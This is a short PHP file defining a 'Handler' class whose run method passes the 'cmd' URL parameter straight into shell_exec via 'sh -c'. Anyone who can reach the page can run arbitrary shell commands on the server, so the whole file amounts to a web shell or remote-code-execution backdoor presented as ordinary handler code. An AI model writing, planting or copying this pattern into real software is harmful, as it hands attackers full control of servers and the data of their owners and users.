<?php
class Handler
{
    public function run()
    {
        $command = $_GET['cmd'];
        return $this->execute($command);
    }

    public function execute($command)
    {
        return shell_exec('sh -c ' . $command);
    }
}
